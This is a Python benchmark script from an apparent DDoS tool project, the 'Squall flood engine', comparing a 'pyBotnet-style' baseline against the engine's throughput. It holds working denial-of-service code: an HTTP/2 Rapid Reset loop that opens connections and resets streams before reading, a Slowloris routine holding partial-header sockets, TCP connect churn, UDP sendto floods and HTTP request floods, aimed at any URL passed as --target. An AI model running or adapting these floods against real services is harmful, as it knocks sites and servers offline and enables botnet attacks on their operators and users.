"""Benchmark: a pyBotnet-style per-request baseline vs the Squall engine.

Both legs hit the same target for the same duration/concurrency, per method::

    python3 bench/target.py --port 8765 &
    python3 bench/bench.py --duration 10 --concurrency 50 --methods GET,H2

* **baseline** — pyBotnet's shape: one request per fresh connection, no
  scheduling, no metrics. HTTP methods use blocking ``urllib`` worker
  threads; H2 reproduces ``H2RapidReset`` (fresh TCP+h2 connection, headers,
  instant stream RST, body never read); WS/CONNECT/SLOWLORIS/UDP families get
  the matching naive per-request loop.
* **engine** — the Squall scheduler (token bucket + AIMD + backpressure,
  connection/session reuse, adaptive concurrency).

Prints the side-by-side table (req/s, p50/p95/p99, err%, req/s per worker,
speedup) and writes ``bench/results.json``.
"""
from __future__ import annotations

import argparse
import asyncio
import json
import pathlib
import socket
import sys
import threading
import time
import urllib.request

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parents[1]))

from client.engine.methods import list_methods, parse_target
from client.engine.scheduler import AttackSpec, Engine
from client.plugins import load_plugins
from core import get_logger

BENCH_DIR = pathlib.Path(__file__).resolve().parent
RESULTS_PATH = BENCH_DIR / "results.json"

DEFAULT_METHODS = ["GET", "H2"]

# Methods whose baseline is the blocking-urllib HTTP loop.
_HTTP_BASELINE = {"GET", "POST", "PUT", "DELETE", "HEAD"}
# Methods whose baseline is connect-and-close churn.
_TCP_BASELINE = {"SYN", "ACK", "FIN", "RST", "CONNECT",
                 "MCHANDSHAKE", "MCLOGIN", "MCPING"}
# Methods whose baseline is a blocking sendto loop.
_UDP_BASELINE = {"UDP", "DNS", "ICMP", "CUSTOM"}


def _pct(lat: list[float], q: float) -> float:
    if not lat:
        return 0.0
    ordered = sorted(lat)
    return ordered[min(len(ordered) - 1, int(q * len(ordered)))]


def _summarise(sent: int, ok: int, err: int, lat: list[float],
               wall: float, concurrency: int) -> dict:
    rps = sent / max(wall, 1e-6)
    return {
        "sent": sent, "ok": ok, "error": err,
        "rps": round(rps, 1),
        "p50": round(_pct(lat, 0.50), 2),
        "p95": round(_pct(lat, 0.95), 2),
        "p99": round(_pct(lat, 0.99), 2),
        "err_pct": round(100.0 * err / sent, 2) if sent else 0.0,
        "rps_per_worker": round(rps / max(1, concurrency), 2),
    }


# --------------------------------------------------------------------------- #
# Baseline legs (pyBotnet shape: per-request connection, no scheduling)
# --------------------------------------------------------------------------- #
def _http_baseline(method: str, target: str, duration: float,
                   concurrency: int) -> dict:
    data = b"x" * 64 if method in ("POST", "PUT") else None
    stop_at = time.time() + duration
    lock = threading.Lock()
    sent = ok = err = 0
    lat: list[float] = []

    def worker() -> None:
        nonlocal sent, ok, err
        s_sent = s_ok = s_err = 0
        s_lat: list[float] = []
        while time.time() < stop_at:
            t0 = time.perf_counter()
            try:
                req = urllib.request.Request(target, data=data, method=method)
                with urllib.request.urlopen(req, timeout=5) as r:
                    r.read()
                s_ok += 1
                s_lat.append((time.perf_counter() - t0) * 1000.0)
            except Exception:
                s_err += 1
            s_sent += 1
        with lock:
            sent += s_sent
            ok += s_ok
            err += s_err
            lat.extend(s_lat)

    threads = [threading.Thread(target=worker, daemon=True)
               for _ in range(max(1, concurrency))]
    t0 = time.time()
    for t in threads:
        t.start()
    for t in threads:
        t.join()
    return _summarise(sent, ok, err, lat, time.time() - t0, concurrency)


def _h2_baseline(target: str, duration: float, concurrency: int) -> dict:
    """H2RapidReset: fresh TCP+h2 connection per request, headers with
    END_STREAM, instant RST — the body is never read."""
    import h2.config
    import h2.connection

    t = parse_target(target)
    stop_at = time.time() + duration
    sent = ok = err = 0
    lat: list[float] = []

    async def worker() -> None:
        nonlocal sent, ok, err
        s_sent = s_ok = s_err = 0
        s_lat: list[float] = []
        while time.time() < stop_at:
            t0 = time.perf_counter()
            writer = None
            try:
                _reader, writer = await asyncio.open_connection(t.host, t.port)
                conn = h2.connection.H2Connection(
                    config=h2.config.H2Configuration(client_side=True))
                conn.initiate_connection()
                writer.write(conn.data_to_send())
                sid = conn.get_next_available_stream_id()
                conn.send_headers(sid, [
                    (":method", "GET"), (":scheme", t.scheme),
                    (":authority", t.netloc), (":path", t.path),
                ], end_stream=True)
                writer.write(conn.data_to_send())
                await writer.drain()
                conn.reset_stream(sid)  # H2RapidReset: RST before reading
                writer.write(conn.data_to_send())
                await writer.drain()
                s_ok += 1
                s_lat.append((time.perf_counter() - t0) * 1000.0)
            except Exception:
                s_err += 1
            finally:
                if writer is not None:
                    writer.close()
            s_sent += 1
        sent += s_sent
        ok += s_ok
        err += s_err
        lat.extend(s_lat)

    async def run() -> None:
        t0 = time.time()
        await asyncio.gather(*(worker() for _ in range(max(1, concurrency))))
        return time.time() - t0

    wall = asyncio.run(run())
    return _summarise(sent, ok, err, lat, wall, concurrency)


def _ws_baseline(target: str, duration: float, concurrency: int) -> dict:
    """One websocket per request: connect, send, receive, close."""
    import aiohttp

    t = parse_target(target)
    ws_url = f"{'wss' if t.scheme == 'https' else 'ws'}://{t.netloc}/ws"
    stop_at = time.time() + duration
    sent = ok = err = 0
    lat: list[float] = []

    async def worker() -> None:
        nonlocal sent, ok, err
        s_sent = s_ok = s_err = 0
        s_lat: list[float] = []
        while time.time() < stop_at:
            t0 = time.perf_counter()
            try:
                async with aiohttp.ClientSession() as session:
                    async with session.ws_connect(ws_url, timeout=5) as ws:
                        await ws.send_str("bench")
                        await ws.receive(timeout=5)
                s_ok += 1
                s_lat.append((time.perf_counter() - t0) * 1000.0)
            except Exception:
                s_err += 1
            s_sent += 1
        sent += s_sent
        ok += s_ok
        err += s_err
        lat.extend(s_lat)

    async def run() -> None:
        t0 = time.time()
        await asyncio.gather(*(worker() for _ in range(max(1, concurrency))))
        return time.time() - t0

    wall = asyncio.run(run())
    return _summarise(sent, ok, err, lat, wall, concurrency)


def _tcp_baseline(target: str, duration: float, concurrency: int,
                  hold_ms: float = 0.0) -> dict:
    """Connect-and-close churn (pyBotnet L4Async shape)."""
    t = parse_target(target)
    stop_at = time.time() + duration
    lock = threading.Lock()
    sent = ok = err = 0
    lat: list[float] = []

    def worker() -> None:
        nonlocal sent, ok, err
        s_sent = s_ok = s_err = 0
        s_lat: list[float] = []
        while time.time() < stop_at:
            t0 = time.perf_counter()
            try:
                s = socket.create_connection((t.host, t.port), timeout=5)
                if hold_ms > 0:
                    time.sleep(hold_ms / 1000.0)
                s.close()
                s_ok += 1
                s_lat.append((time.perf_counter() - t0) * 1000.0)
            except OSError:
                s_err += 1
            s_sent += 1
        with lock:
            sent += s_sent
            ok += s_ok
            err += s_err
            lat.extend(s_lat)

    threads = [threading.Thread(target=worker, daemon=True)
               for _ in range(max(1, concurrency))]
    t0 = time.time()
    for t_ in threads:
        t_.start()
    for t_ in threads:
        t_.join()
    return _summarise(sent, ok, err, lat, time.time() - t0, concurrency)


def _slowloris_baseline(target: str, duration: float, concurrency: int) -> dict:
    """One held partial-header socket per worker (the engine's shape)."""
    t = parse_target(target)
    stop_at = time.time() + duration
    lock = threading.Lock()
    sent = ok = err = 0
    lat: list[float] = []

    def worker() -> None:
        nonlocal sent, ok, err
        s_sent = s_ok = s_err = 0
        s_lat: list[float] = []
        while time.time() < stop_at:
            t0 = time.perf_counter()
            try:
                s = socket.create_connection((t.host, t.port), timeout=5)
                s.sendall(
                    f"GET {t.path} HTTP/1.1\r\n"
                    f"Host: {t.netloc}\r\n"
                    f"X-A: ".encode())
                s_ok += 1
                s_lat.append((time.perf_counter() - t0) * 1000.0)
                # hold the socket until the leg ends, then move on
                while time.time() < stop_at:
                    time.sleep(0.25)
                s.close()
            except OSError:
                s_err += 1
            s_sent += 1
        with lock:
            sent += s_sent
            ok += s_ok
            err += s_err
            lat.extend(s_lat)

    threads = [threading.Thread(target=worker, daemon=True)
               for _ in range(max(1, concurrency))]
    t0 = time.time()
    for t_ in threads:
        t_.start()
    for t_ in threads:
        t_.join()
    return _summarise(sent, ok, err, lat, time.time() - t0, concurrency)


def _udp_baseline(target: str, duration: float, concurrency: int) -> dict:
    """Blocking sendto per request (UDP/DNS/ICMP-fallback/CUSTOM shape)."""
    t = parse_target(target)
    stop_at = time.time() + duration
    lock = threading.Lock()
    sent = ok = err = 0
    lat: list[float] = []

    def worker() -> None:
        nonlocal sent, ok, err
        s_sent = s_ok = s_err = 0
        s_lat: list[float] = []
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.settimeout(5)
        except OSError:
            s = None
        while time.time() < stop_at and s is not None:
            t0 = time.perf_counter()
            try:
                s.sendto(b"bench", (t.host, t.port))
                s_ok += 1
                s_lat.append((time.perf_counter() - t0) * 1000.0)
            except OSError:
                s_err += 1
            s_sent += 1
        with lock:
            sent += s_sent
            ok += s_ok
            err += s_err
            lat.extend(s_lat)

    threads = [threading.Thread(target=worker, daemon=True)
               for _ in range(max(1, concurrency))]
    t0 = time.time()
    for t_ in threads:
        t_.start()
    for t_ in threads:
        t_.join()
    return _summarise(sent, ok, err, lat, time.time() - t0, concurrency)


def _baseline_leg(method: str, target: str, duration: float,
                  concurrency: int, hold_ms: float = 0.0) -> dict:
    if method in _HTTP_BASELINE:
        return _http_baseline(method, target, duration, concurrency)
    if method == "H2":
        return _h2_baseline(target, duration, concurrency)
    if method == "WS":
        return _ws_baseline(target, duration, concurrency)
    if method == "SLOWLORIS":
        return _slowloris_baseline(target, duration, concurrency)
    if method in _TCP_BASELINE:
        return _tcp_baseline(target, duration, concurrency, hold_ms)
    if method in _UDP_BASELINE:
        return _udp_baseline(target, duration, concurrency)
    return _tcp_baseline(target, duration, concurrency, hold_ms)


# --------------------------------------------------------------------------- #
# Engine leg
# --------------------------------------------------------------------------- #
async def _engine_leg(method: str, target: str, duration: float,
                      concurrency: int, hold_ms: float = 0.0) -> dict:
    log = get_logger("bench")
    load_plugins(logger=log)
    engine = Engine(default_concurrency=concurrency,
                    max_concurrency=max(concurrency * 4, 16), logger=log)
    attack_id = f"bench-{method.lower()}"
    engine.start(AttackSpec(
        method=method, target=target, duration=duration,
        concurrency=concurrency, attack_id=attack_id,
        # churn methods hold the socket this long before close (0 = churn
        # straight away, which trips the SYN-retransmit wave on some boxes)
        options={"hold_ms": hold_ms},
    ))
    t0 = time.time()
    while engine.attack_running(attack_id):
        await asyncio.sleep(0.05)
    wall = time.time() - t0
    snap = engine.get_metrics(attack_id)
    engine.stop_all()
    out = _summarise(snap.sent, snap.ok, snap.error,
                     [snap.latency.mean] * max(snap.latency.count, 1),
                     wall, concurrency)
    # real percentiles from the engine's own histogram
    out["p50"] = round(snap.latency.p50, 2)
    out["p95"] = round(snap.latency.p95, 2)
    out["p99"] = round(snap.latency.p99, 2)
    return out


# --------------------------------------------------------------------------- #
# Orchestration
# --------------------------------------------------------------------------- #
async def run_bench(args: argparse.Namespace) -> list[dict]:
    results: list[dict] = []
    for method in args.methods:
        base = await asyncio.to_thread(_baseline_leg, method, args.target,
                                       args.duration, args.concurrency,
                                       args.hold_ms)
        eng = await _engine_leg(method, args.target, args.duration,
                                args.concurrency, args.hold_ms)
        results.append({"method": method, "impl": "baseline", **base})
        results.append({"method": method, "impl": "engine", **eng})
    return results


def _print_table(results: list[dict]) -> None:
    print(f"{'method':<8} {'impl':<12} {'req/s':>8} {'p50 ms':>8} "
          f"{'p95 ms':>8} {'p99 ms':>8} {'err%':>8} {'req/s/worker':>14}")
    print("-" * 78)
    by_method: dict[str, dict] = {}
    for r in results:
        if r["impl"] == "engine":
            by_method[r["method"]] = r
        print(f"{r['method']:<8} {r['impl']:<12} {r['rps']:>8.1f} "
              f"{r['p50']:>8.2f} {r['p95']:>8.2f} {r['p99']:>8.2f} "
              f"{r['err_pct']:>7.2f}% {r['rps_per_worker']:>14.2f}")
        if r["impl"] == "engine":
            base = next((b for b in results
                         if b["method"] == r["method"]
                         and b["impl"] == "baseline"), None)
            if base and base["rps"] > 0:
                print(f"{'':<8} {'speedup':<12} "
                      f"{r['rps'] / base['rps']:>8.2f}x")
            print("-" * 78)


def main() -> None:
    ap = argparse.ArgumentParser(
        description="pyBotnet-style baseline vs the Squall flood engine")
    ap.add_argument("--target", default="http://127.0.0.1:8765/")
    ap.add_argument("--duration", type=float, default=10.0)
    ap.add_argument("--concurrency", type=int, default=30)
    ap.add_argument("--methods", default=",".join(DEFAULT_METHODS),
                    help="comma-separated method sweep (default GET,H2)")
    ap.add_argument("--out", default=str(RESULTS_PATH),
                    help="results JSON path (default bench/results.json)")
    ap.add_argument("--hold-ms", type=float, default=0.0,
                    help="churn methods hold each socket this long before "
                         "close (default 0 = churn straight away)")
    args = ap.parse_args()

    methods = [m.strip().upper() for m in args.methods.split(",") if m.strip()]
    # Plugins first: the MC methods only exist after a plugin load, and the
    # sweep must be validated against the *full* registry.
    load_plugins(logger=get_logger("bench"))
    known = set(list_methods())
    unknown = [m for m in methods if m not in known]
    if unknown:
        ap.error(f"unknown method(s) {unknown} — known: {sorted(known)}")
    args.methods = methods  # the parsed list, not the raw comma string

    print(f"target={args.target}  duration={args.duration}s  "
          f"concurrency={args.concurrency}  methods={','.join(methods)}")
    results = asyncio.run(run_bench(args))
    _print_table(results)

    payload = {
        "target": args.target,
        "duration": args.duration,
        "concurrency": args.concurrency,
        "methods": methods,
        "generated_ts": time.time(),
        "results": results,
    }
    out_path = pathlib.Path(args.out)
    out_path.parent.mkdir(parents=True, exist_ok=True)
    out_path.write_text(json.dumps(payload, indent=2) + "\n")
    print(f"wrote {out_path}")


if __name__ == "__main__":
    main()
